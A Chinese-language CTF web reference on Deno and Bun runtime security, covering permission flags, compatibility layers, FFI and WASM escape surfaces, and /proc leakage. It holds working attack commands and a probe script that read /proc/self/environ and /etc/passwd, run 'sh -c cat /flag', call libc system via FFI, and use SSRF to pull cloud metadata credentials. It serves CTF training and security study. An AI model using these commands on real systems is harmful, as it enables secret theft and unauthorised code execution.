---
title: "CTF Web - Deno/Bun 运行时安全边界"
categories: ["web"]
topics:
  - "Deno 权限标志粒度与 --allow-* 语义"
  - "npm:/node: 兼容层与 lifecycle 脚本执行差异"
  - "Bun 的 node 兼容、--bun 与 bun:ffi 逃逸面"
  - "eval / new Function / WASM 动态求值原语"
  - "只读沙箱下的 /proc 泄露与升级路径"
signals:
  - "响应头 Server 为空且 404 响应体恰为 `Not Found`（Deno.serve 默认）"
  - "报错原文含 `PermissionDenied: Requires read access to` 或 `Requires net access to`"
  - "目录或响应体出现 `deno.json`、`deno.lock`、`bun.lockb`、`bun.lock`"
  - "源码片段含 `Deno.Command(`、`Deno.readTextFile(`、`Bun.spawn(`、`Bun.file(`"
  - "URL 路径出现 `npm:`、`jsr:`、`node:` 前缀或 `esm.sh`、`jsdelivr` 引用"
  - "404 页返回 `Bun v1.x` 版本字符串或 `bun --version` 输出被反射"
  - "响应 JSON 含 `\"code\":\"PermissionDenied\"` 或 `\"name\":\"NotCapable\"`"
  - "上传接口后立即出现 `image/webp` 转换、`new Worker(` 或 `import.meta.resolve` 调用"
load_when: "目标为 TypeScript/JavaScript 服务端、出现 Deno 或 Bun 指纹、需要判断权限沙箱强度与逃逸路线时加载本文"
---

# CTF Web - Deno/Bun 运行时安全边界

> **适用版本**：Deno 1.30–2.4、Bun 1.0–1.2、Node.js 20–22 permission model；Deno Deploy 无 fs/子进程
> **最后更新**：2026-12-13
> **覆盖**：--allow-* 粒度、兼容层 lifecycle、ffi/wasm 求值面、/proc 读取链、版本指纹、逃逸判定
> **参考**：Deno Runtime Fundamentals、Bun Docs、Node.js Permission Model、WebAssembly Core Specification

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

发现服务端跑的是 JS/TS 而不是 Node 时，第一件事不是找注入点，而是确定「运行时给了什么权限」。Deno 的错误信息自带答案，Bun 则几乎没有约束。

- 看到 404 响应体正好是 `Not Found`、`Content-Type: text/plain;charset=UTF-8` 且无 `X-Powered-By`，说明是 `Deno.serve` 默认 handler，不是 Express/Koa。
- 看到报错 `PermissionDenied: Requires read access to "/flag", run again with the --allow-read flag`，说明这是 Deno 且未授予该路径读权限——错误信息里的路径就是开发者想读的目标，直接指出高价值文件。
- 看到 `NotCapable: Requires env access to "SECRET_KEY"`，说明代码尝试读环境变量被拦，同时泄露了变量名，可转去 `/proc/self/environ` 用读权限兜一条路。
- 看到报错栈里出现 `ext:deno_http`、`deno:core`、`ext:deno_net`，说明是 Deno 原生 HTTP 栈而非 npm 的 `http` 模块。
- 看到 `Bun v1.1.x` 出现在 404 页或 `Server: Bun` 头，说明是 Bun，此时 `Bun.file`/`Bun.spawn` 无权限门，任何路径穿越即任意文件读。
- 看到目录里能列出 `deno.json` / `deno.jsonc`，说明任务是权限配置问题，`tasks` 与 `imports` 字段直接给出启动方式与别名映射。
- 看到依赖清单里有 `bun.lockb`（二进制）或文本 `bun.lock`，说明用 Bun 安装，`trustedDependencies` 与 `--ignore-scripts` 决定 postinstall 是否执行。
- 看到 `node:` 前缀导入（`node:fs`、`node:child_process`）却跑在 Deno 上，说明走了 node 兼容层，其权限仍需 Deno 的 `--allow-*`，不能按 Node 习惯推断。
- 看到 `image/*` 上传后由 `Deno.Command("magick", ...)` 或 `sharp` 处理，说明读权限可能只授予了临时目录，逃逸点在上游解释器而不在 JS。
- 看到应用使用 `Deno.Kv`、`Deno.cron`、`Deno.openKv` 等 Deno Deploy 专属 API，说明运行在没有文件系统与子进程的边缘环境，任意文件读取路线直接作废，应转向 KV 越权与 SSRF。

决策树（看到 X → 立刻做什么）：

1. 看到 `PermissionDenied` 原文 → 抄下被拒的 flag 与路径，构造「半权限」假设（只给了 read 还是连 read 都没有），再决定是读文件还是打 SSRF。
2. 看到 `--allow-net` 已开但 `--allow-read` 未开 → 优先找 SSRF 打内网元数据或本地管理端口，而不是继续找文件读。
3. 看到 `--allow-read` 已开但 `--allow-run` 未开 → 目标改成 `/proc/self/environ`、`/proc/self/cmdline`、`/proc/self/maps`，从环境里取 flag 或密钥。
4. 看到 `--allow-run` 已开 → 停止找花活，直接 `Deno.Command("sh", {args:["-c","cat /flag"]})`，这是最短路。
5. 看到 Bun 且存在任意文件读 → 立刻试 `Bun.file("/proc/self/environ")`，Bun 不校验路径，无需考虑 allowlist。
6. 看到 `bun:ffi` 或 `--allow-ffi` → 把 JS 求值原语升级为原生调用，`dlopen("libc.so.6")` 后直接 `system`。
7. 看到 sourcemap（`.js.map`）可访问 → 先还原源码再谈利用，TS 服务端的 map 通常包含完整路由与 secret 判断逻辑。

按序补测（命中即止，别一次全打）：

1. `curl -si http://t:8000/__nonexistent__` 取默认 404 与 Server 头，确定 Deno/Bun/Node。
2. `curl -si http://t:8000/deno.json`、`/deno.lock`、`/bun.lock`、`/package.json`、`/.env` 取配置。
3. 对已知 JS 路径追加 `.map`（`/app.js.map`、`/server.ts.map`）取源码。
4. 触发一次类型错误（传 `null`、传数组）看栈帧里是否出现 `ext:deno_*`。
5. 用一个需要越权的动作（读不存在文件的接口、请求外网 URL 的接口）诱发 `PermissionDenied`，读出权限清单。

## 核心知识点

### Deno 的权限模型：默认全禁，按 capability 放行

- Deno 默认无任何 IO 能力：无网络、无文件、无环境变量、无子进程，全部要靠命令行 flag 显式授予。
- 细粒度 flag 为 `--allow-read[=path,...]`、`--allow-write`、`--allow-net[=host:port,...]`、`--allow-env[=VAR,...]`、`--allow-run[=bin,...]`、`--allow-ffi`、`--allow-sys`、`--allow-hrtime`、`--allow-import`，`-A` 等价于全开。
- `--allow-net=example.com` 是「主机 + 任意端口」，不带端口时等于全端口放行；`--allow-net=127.0.0.1:8080` 才是精确到端口。
- `--allow-read=.` 只覆盖当前工作目录及其子目录，`/flag`、`/proc`、`/etc/passwd` 仍在拒绝区；这是 CTF 里最常见的「有读权限却读不到 flag」。
- `--allow-env` 不带参数时放行全部变量；带参数时只放行列出的名字，`Deno.env.toObject()` 会直接抛 `NotCapable`。
- 权限检查在调用点同步抛出 `Deno.errors.NotCapable`（`name:"NotCapable"`），消息体含 `Requires <x> access to "<target>"`，是信息泄露的金矿。
- 运行时可用 `Deno.permissions.query({name:"read", path:"/flag"})` 查询而不触发异常，返回 `{state:"granted"|"denied"|"prompt"}`。
- `Deno.permissions.request()` 只在 `--unstable` 且交互式 TTY 下有效，服务端进程里恒为 `denied`，别指望运行时提权。
- Deno 2 起 `Deno.run` 被移除，改为 `new Deno.Command(bin, {args})` + `.output()`/`.outputSync()`；老 payload 要按版本改写。
- `--allow-import` 控制远程模块导入的主机白名单，默认允许 `deno.land`、`jsr.io`、`esm.sh`、`cdn.jsdelivr.net`、`raw.githubusercontent.com` 等；自定义域名默认被拒。
- Deno Deploy 是另一套模型：没有 `--allow-*`，直接没有文件系统、没有子进程，`Deno.readTextFile` 抛 `TypeError` 而非权限错。

| 场景 | 判据 | 动作 |
| --- | --- | --- |
| 只给 `--allow-read` | 报错只涉及 read/net 中的 read | 读 `/proc/self/environ`、`/proc/self/cmdline` 取秘密 |
| 只给 `--allow-net` | 控制台能看到出网请求 | 打内网 169.254.169.254、redis、本地管理口 |
| 给了 `--allow-run` | `Deno.Command` 不抛错 | 直接 `sh -c` 读 flag，无需绕过 |
| 给了 `--allow-ffi` | `Deno.dlopen` 可用 | libc `system` 调用，绕开 run 限制 |
| 跑在 Deploy | `Deno.openKv` 可用、fs 抛 TypeError | 放弃文件读取，转 KV 与 SSRF |

```bash
# 从错误里反推权限边界：触发一次必然越权的读
curl -s "http://t:8000/api/read?p=/flag" | head -5
curl -s "http://t:8000/api/read?p=/proc/self/environ" | tr '\0' '\n' | head -20
```

### npm:/node: 兼容层：权限不继承，脚本不静默执行

- `npm:` 说明符（`import express from "npm:express@4"`）走 Deno 的 npm 兼容层，包体解压到 `$DENO_DIR/npm/`，但能力仍由 Deno flag 决定。
- `node:` 内置模块（`node:fs`、`node:child_process`、`node:net`）由 Deno 用 Rust 重实现，`node:fs` 的每次调用都经过同一套权限检查。
- 反过来的坑：`node:child_process` 的 `execSync` 在 Deno 下需要 `--allow-run`，但错误信息是 Node 风格的 `Error: spawn EACCES` 还是 Deno 的 `NotCapable`，取决于具体版本，别只认一种字符串。
- Deno 对 npm 包默认不执行 `postinstall`/`prepare` 等 lifecycle 脚本，因此「装包即 RCE」在 Deno 侧通常不成立。
- Bun 相反：`bun install` 会为 `trustedDependencies` 中的包执行 lifecycle 脚本，脚本以当前用户、无沙箱执行，`--ignore-scripts` 是唯一开关。
- 依赖投毒因此有两条不同路线：Deno 走「代码被 import 后执行」的顶层副作用，Bun 走 `postinstall`。
- `deno.json` 的 `imports` 字段可以做别名，`{"imports":{"db":"npm:pg"}}`；别名是找 sink 的地图，不是安全边界。
- `deno.json` 的 `tasks` 字段直接写着生产启动命令，能读到它就知道 `-A` 是否被滥用。
- `deno.lock` 与 `bun.lock` 含完整依赖树与 integrity，可用于定位已知漏洞版本。
- `NODE_OPTIONS`、`NODE_PATH` 在 Deno 下大部分被忽略；在 Bun 下 `NODE_OPTIONS` 仍生效，是注入 loader 的入口。

### Bun 的 node 兼容与 --bun

- Bun 直接实现 Node 的 `fs`、`child_process`、`net`、`http`，且没有任何权限门：`Bun.file("/flag").text()` 与 `require("fs").readFileSync` 都直接成功。
- `bun run x.ts` 默认用 Bun 运行时跑 TS；`bun --bun run <cli>` 强制用 Bun 执行而非回落到 node，是判断「某个 CLI 是否跑在 Bun 上」的关键。
- `bun run --smol` 改变 GC 与内存上限，不影响安全语义，但会让大 payload 提前 OOM，构造长链时要注意。
- `Bun.serve({fetch})` 的默认 404 与 Deno 不同，响应体为 `Not Found` 且可能带 `Server: Bun`，这是可靠指纹。
- `Bun.spawn(["sh","-c","id"])`、`Bun.$` 模板标签（`await $\`id\``）都是命令执行原语，无 flag 可关。
- `Bun.file()` 接受任意路径，包括 `/proc/self/environ`、`/dev/fd/*`，也可 `Bun.write("/tmp/x", data)` 落盘后由其他组件加载。
- `bun:ffi` 的 `dlopen` 不需要任何声明，`symbols: { system: { args: ["cstring"], returns: "void" } }` 即可调用 libc。
- `Bun.password.hash/verify` 默认 argon2id，CTF 里常被用来藏 flag 校验逻辑，`verify` 的布尔返回可被时序或短路利用。
- `Bun.sql` / `Bun.SQL` 走原生驱动，SQL 注入的报错文本与 pg/mysql2 不同，可作为识别点。
- Bun 1.1 之后 `--hot` 会保留模块缓存，热重载场景下全局状态不会清空，可利用来跨请求留后门对象。

```ts
// Bun 下最短的任意文件读 + 命令执行，不需要任何 flag
const f = Bun.file("/proc/self/environ");
console.log((await f.text()).split("\0").filter(s => /FLAG|SECRET|KEY/.test(s)));
const p = Bun.spawn(["sh", "-c", "cat /flag"], { stdout: "pipe" });
console.log(await new Response(p.stdout).text());
```

### 动态求值面：eval、Function、WASM、FFI

- `eval` 与 `new Function` 在 Deno/Bun 都可用，且不受权限 flag 约束（它们只能做 JS 层的事）。
- JS 层求值本身拿不到文件，但可以复用进程里已加载的模块：`process.mainModule`、`globalThis` 上挂的客户端对象、已实例化的 `Deno.Command` 引用。
- Bun 的 `import.meta.require`、`createRequire` 能加载任意本地 `.node` 原生模块，等于原生代码执行。
- Deno 的 `Deno.dlopen` 需要 `--allow-ffi`；一旦有该 flag，`dlopen("libc.so.6")` 取 `system` 后是无限制逃逸。
- WASM 默认只能访问自己的线性内存，没有 syscall；但 WASI 目标（`--allow-wasi`/`wasi` 模块）会重新引入文件与网络能力，是最常被忽视的旁路。
- `WebAssembly.instantiate` 的 import 对象由宿主提供，若宿主把 `fs.readFile` 挂进 imports，WASM 就获得了宿主权限（这是设计缺陷而非漏洞）。
- `Deno.core.evalContext` / `--v8-flags=--allow-natives-syntax` 只影响调试，不越过权限检查。
- 模板引擎类库（EJS、Handlebars）在 Deno 下用 `new Function` 编译模板，SSTI 会退化为 JS 注入，配合 `globalThis` 上的引用常能拼出 RCE。
- `structuredClone` 与 `postMessage` 的序列化边界不是安全边界，Worker 与主线程共享同一 capability 集合。
- `Deno.serve` 的 handler 抛错会被框架包装成 500，但 `NotCapable` 的 message 仍会进日志或响应体，取决于是否有自定义 error handler。

### 只读沙箱的 /proc 泄露链

- `/proc/self/environ` 在 Linux 上是 `/proc/<pid>/environ` 的软链，内容为 `KEY=VALUE\0` 拼接，一次读全量环境变量。
- 读它只需要对 `/proc/self/environ` 的读权限，不需要 `--allow-env`，所以「禁 env 但开 read」是纸糊的隔离。
- `/proc/self/cmdline` 给出完整启动命令，直接暴露 `--allow-*` 列表与入口脚本路径。
- `/proc/self/maps` 给出加载的 `.so` 与 V8 堆区间，用于确认是否有 ffi 可用、libc 基址大致范围。
- `/proc/self/cwd` 是符号链接，指向进程工作目录，可用来把相对路径还原成绝对路径再读。
- `/proc/1/environ` 在读权限足够宽时常能读到容器编排注入的 secret，比 `self` 更有价值。
- 容器里 `/proc/sys/kernel/core_pattern`、`/proc/self/mountinfo` 可确认是否特权、是否挂载了宿主路径。
- Deno 的 `--allow-read=/tmp` 精确限制下，`/proc` 不可读，此时改走 `Deno.env.get`（需 env 权限）或 SSRF。
- 一个常见组合：`--allow-read` + `--allow-net` 但无 `--allow-run`，攻击者用读权限确认内网结构，再用 fetch 打元数据服务拿凭证。

```bash
# 一次请求把权限、入口、环境全部吐出来
for f in cmdline environ maps cwd; do
  echo "== $f"; curl -s "http://t:8000/read?p=/proc/self/$f" | head -c 800; echo
done
```

### 版本差异与指纹表

- Deno 1.x 的 `Deno.run` 在 2.0 移除；面向 1.x 的 payload 在 2.x 会报 `Deno.run is not a function`。
- Deno 2 默认要求 `--allow-import` 才能导入非白名单远程模块，1.x 无此限制，远程 import 型 payload 在 2.x 常静默失败。
- Bun 1.0 的 `Bun.serve` 只支持 `fetch` 回调；1.1+ 增加 `routes`，路由匹配差异会影响 path traversal 的命中。
- Bun 1.1.30 前后对 `node:http` 的 header 处理有变化，请求走私类测试要按版本区分。
- Node 20 起有 `--experimental-permission`、21+ 稳定为 `--permission`，配 `--allow-fs-read`/`--allow-fs-write`/`--allow-child-process`；即便跑的是 `node`，也要先确认是否启用了该模型。
- 判断版本的最快方式不是 banner，而是错误文案：Deno 的 `NotCapable` 与 Bun 的 `Error: ENOENT` 前缀完全不同。
- `deno --version` 输出三行（deno、v8、typescript），`bun --version` 一行；若能命令执行，直接取。

## 攻击链与解题流程

### Step 1 指纹与权限边界测绘

**目的**：确定运行时是 Deno、Bun 还是伪装成它们的 Node，并拿到已授予的 capability 列表。

**命令**：
```bash
curl -si http://T:PORT/does-not-exist | sed -n '1,10p'
curl -s http://T:PORT/deno.json http://T:PORT/package.json http://T:PORT/bun.lock | head -40
```

**失败分支**：404 被自定义 handler 吞掉时，改用触发类型错误的路径（`?id[]=1`、`?id=null`）逼出栈帧；仍无信息则走 Step 2 拿源码。

### Step 2 取源码与启动配置

**目的**：把 TS 编译产物还原成可读路由表，找出读文件、发请求、起子进程的 sink。

**命令**：
```bash
for p in /app.js.map /server.ts.map /src/index.ts.map /static/main.js.map; do
  curl -s -o /dev/null -w "%{http_code} $p\n" "http://T:PORT$p"
done
```

**失败分支**：map 不可访问时，用 Step 1 的报错栈里的文件名做目录爆破（`/.git/HEAD`、`/src/`、`/dist/`），或从 `import.meta.url` 推导的静态目录取。

### Step 3 定位可控输入到 sink 的路径

**目的**：确认参数是否未经检查就进入 `Deno.readTextFile` / `Bun.file` / `fetch` / `Deno.Command`。

**命令**：
```bash
curl -s "http://T:PORT/api/fetch?url=http://127.0.0.1:8000/deno.json"
curl -s "http://T:PORT/api/read?path=../../etc/passwd"
```

**失败分支**：参数被白名单过滤时，改测 URL 解析差异（`@`、`#`、反斜杠、`%2f`）与二次解码；若 sink 是 `fetch`，优先试 `file://`（Deno 会拒绝）与 `http://169.254.169.254/latest/meta-data/`。

### Step 4 用已有 capability 换取秘密

**目的**：在不开新权限的前提下，把 read 或 net 变成 flag 或凭证。

**命令**：
```bash
curl -s "http://T:PORT/api/read?path=/proc/self/environ" | tr '\0' '\n' | grep -iE 'flag|key|token|secret'
curl -s "http://T:PORT/api/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/"
```

**失败分支**：`/proc` 被路径白名单挡住时，转读应用自身配置（`/app/.env`、`/app/config.json`）；environ 无秘密则回到 Step 3 找第二个 sink。

### Step 5 从读升级到执行并取 flag

**目的**：把文件读或 SSRF 升级成命令执行，或直接读到 flag 文件。

**命令**：
```bash
# 有 --allow-run 时
curl -s "http://T:PORT/api/run?cmd=cat%20/flag"
# 有 --allow-ffi 时（Bun 无需 flag）
curl -s "http://T:PORT/api/eval" -d 'code=Bun.spawnSync(["sh","-c","cat /flag"]).stdout'
```

**失败分支**：`--allow-run` 未开且无 ffi 时，改打依赖链：投毒的 npm 包（Bun 走 postinstall）、WASM 宿主导入、或反序列化到 `child_process` 引用；都失败则回到 Step 4 只取信息类 flag。

## 常见变体与绕过

- **`-A` 全开**：启动参数直接 `-A`，所有 sink 一步到 RCE；判据是任意越权读都不再抛 `NotCapable`。
- **精确路径白名单**：`--allow-read=/app/uploads`，`../` 被规范化后仍落在白名单内才放行；判据是 `/etc/passwd` 被拒但 `/app/uploads/../../flag` 也拒。
- **符号链接绕过**：在白名单目录内创建指向 `/flag` 的 symlink，读权限按目标路径判定则失败，按链接路径判定则成功；判据是同一路径两次读结果不同。
- **`--allow-net` 精确主机**：只允许 `api.internal:443`，SSRF 需借该主机的开放重定向或 DNS rebinding；判据是直接打 `169.254.169.254` 超时但打 `api.internal` 有响应。
- **Bun postinstall 投毒**：`package.json` 的 `postinstall` 在 `bun install` 时执行；判据是构建日志出现自定义 echo 或 `node_modules/.bin` 内出现新文件。
- **Deno 远程 import 白名单滥用**：从 `esm.sh`/`jsdelivr` 拉可控包（若上游可发布），借默认白名单出网；判据是 `--allow-import` 报错里列出允许的主机。
- **WASI 旁路**：把 payload 编译成 wasm32-wasi，宿主用 `WebAssembly.instantiate` + wasi imports 运行时获得 fs 权限；判据是进程出现 `wasi_snapshot_preview1` 导入。
- **Worker 越权**：Worker 内 `Deno.permissions` 与主线程同集合，但部分版本对 `postMessage` 传 `MessagePort` 的处理有差异；判据是主线程拒绝、Worker 内成功的同一调用。
- **sourcemap 反查 secret**：`.map` 的 `sourcesContent` 含原始 TS，常直接写着 `FLAG` 比较逻辑或硬编码 key；判据是 map 体积远大于 js。
- **Deno Deploy 专用绕过**：无 fs 时改打 `Deno.openKv` 的 key 越权与 `Deno.cron` 注入；判据是 `readTextFile` 抛 `TypeError` 而非权限错。

## 工具与脚本模板

1. `curl -si http://T/` —— 取响应头与默认 404，判 Deno/Bun/Node。
2. `deno --version` / `bun --version` —— 拿到确切版本，决定 payload 写法。
3. `deno info --json ./server.ts` —— 依赖图与模块来源，确认是否走 npm 兼容层。
4. `deno check server.ts` —— 不执行也能暴露类型与缺失模块，用于本地复现环境。
5. `deno eval 'console.log(Deno.permissions.querySync({name:"read",path:"/flag"}))'` —— 本地验证权限语义。
6. `bun --print 'await Bun.file("/proc/self/environ").text()'` —— 一行验证 Bun 无路径校验。
7. `bun pm ls` —— 依赖树，定位已知漏洞版本。
8. `grep -rn "Deno.Command\|Bun.spawn\|child_process" src/` —— 找 sink。
9. `nmap -sV -p- T` —— 找第二个暴露的端口（调试口、管理口）。
10. `curl --path-as-is "http://T/api/read?p=../../flag"` —— 阻止客户端规范化，测服务端规范化差异。
11. `jq -r '.sourcesContent[]' app.js.map` —— 从 sourcemap 直接抽源码。
12. `semgrep --config p/javascript` —— 批量找 eval/function 构造与命令拼接。

```python
# probe_deno.py：按能力矩阵逐项探测，输出可利用的 capability
# 依赖：requests
import requests, sys
BASE = sys.argv[1].rstrip("/")
PROBES = {
    "read_flag":      "/api/read?p=/flag",
    "read_environ":   "/api/read?p=/proc/self/environ",
    "read_passwd":    "/api/read?p=/etc/passwd",
    "net_meta":       "/api/fetch?url=http://169.254.169.254/latest/meta-data/",
    "run_id":         "/api/run?cmd=id",
}
for name, path in PROBES.items():
    try:
        r = requests.get(BASE + path, timeout=6)
        body = r.text[:200].replace("\n", " ")
        verdict = "HIT" if r.status_code == 200 and "NotCapable" not in body else "miss"
        print(f"[{verdict:4}] {name:14} {r.status_code} {body}")
    except Exception as e:
        print(f"[ERR ] {name:14} {e}")
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| 报错说没有 read 权限，但 `/proc/self/environ` 能读 | 白名单路径覆盖了 `/proc` 却没覆盖 `/flag` | 把 read 当「部分可信」，先枚举可读路径再找秘密 |
| 以为 Deno 会执行 npm 的 postinstall | Deno 兼容层默认不跑 lifecycle 脚本 | 改找 import 时的顶层副作用，或转 Bun 目标 |
| Bun 下 `Deno.Command` 报未定义 | 运行时混用，代码里写死了 Deno API | 用 `Bun.spawn`/`Bun.$` 重写，二者 API 不通用 |
| 触发 `NotCapable` 后把响应当 500 放弃 | 框架 error handler 吞了 message | 打开 `--log-level=debug` 或用另一端点诱发同一错误 |
| sourcemap 请求 404 就认为没有源码 | 构建产物未上传 map，或路径在 `/static/js/` 下 | 用栈帧里的文件名反推目录，再看 `.git/HEAD` |
| `--allow-read=.` 被当成全盘可读 | `.` 仅指工作目录 | 用 `Deno.execPath()` 与 `/proc/self/cwd` 确认 cwd 再拼路径 |
| 认为 WASM 一定不能读文件 | 忽略了 wasi imports 与宿主注入 | 抓 wasm 文件用 `wasm2wat` 看 import 段 |

验证：只有当同一路径在「带 `../`」「带符号链接」「URL 编码后」三种形式下返回字节完全一致，才能判定服务端未做规范化。

验证：只有 `NotCapable` 的 message 里明确写出被拒的 flag 名，才能断言该 capability 缺失，其余报错可能是包装层伪造。

验证：只有 `deno info --json` 的依赖树里出现 `npm:` 前缀，才能确认走兼容层，仅看 import 语句不够（可能被别名映射）。

验证：只有在 Bun 下 `Bun.file("/flag").text()` 与 `fs.readFileSync("/flag")` 都返回内容，才能断言「无权限模型」，单一路径成功可能是应用层放行。

验证：只有 `curl --path-as-is` 与服务默认规范化两种请求结果不同，才能判定存在路径解析差异，普通请求相同不代表安全。

## 进阶方向

1. 用 `deno compile` 生成单文件二进制，比对 `--allow-*` 在编译期固化后是否还能被运行期覆盖，验证 capability 是否真被写死。
2. 构造 wasm32-wasi 模块并在 Deno 下用自定义 imports 加载，测量 `wasi_snapshot_preview1` 能否绕过 `--allow-read`，这是可复现的实验。
3. 研究 `--allow-import` 白名单里 `esm.sh` 的转译行为：同一 `?target=deno` 参数是否能把远端代码变成同源模块，进而绕过主机限制。
4. 在 Bun 下用 `bun:ffi` 直接调用 `open`/`read` 系统调用，验证 JS 层审计工具（只扫 `child_process`）的检出盲区。
5. 对比 Deno 1.46 与 2.x 对 `node:child_process` 的权限检查路径，确认是否存在只查 `--allow-run` 而漏掉 `--allow-read` 的版本。
6. 把 `/proc/self/environ` 读取与 V8 堆快照（`--inspect` + `HeapProfiler`）结合，评估只读沙箱能否通过快照泄露进程内 secret。
7. 在 Deno Deploy 模拟环境（`deployctl`）里验证 KV 的 key 前缀越权，确认边缘运行时是否还有第二条数据面。

## 参考来源

- Deno 官方文档：权限与安全模型 —— https://docs.deno.com/runtime/fundamentals/security/（访问于 2026-12-13）
- Deno 仓库（`--allow-*` 实现与变更记录） —— https://github.com/denoland/deno（访问于 2026-12-13）
- Deno 官方博客（版本变更与 `Deno.run` 移除说明） —— https://deno.com/blog（访问于 2026-12-13）
- Bun 文档：Node.js 兼容性 —— https://bun.sh/docs/runtime/nodejs-apis（访问于 2026-12-13）
- Bun 文档：`bun run` 与 `--bun` —— https://bun.sh/docs/cli/run（访问于 2026-12-13）
- Bun 仓库（`bun:ffi`、`Bun.spawn` 实现） —— https://github.com/oven-sh/bun（访问于 2026-12-13）
- Node.js 权限模型文档 —— https://nodejs.org/api/permissions.html（访问于 2026-12-13）
- WebAssembly 核心规范（内存与导入语义） —— https://webassembly.github.io/spec/core/（访问于 2026-12-13）
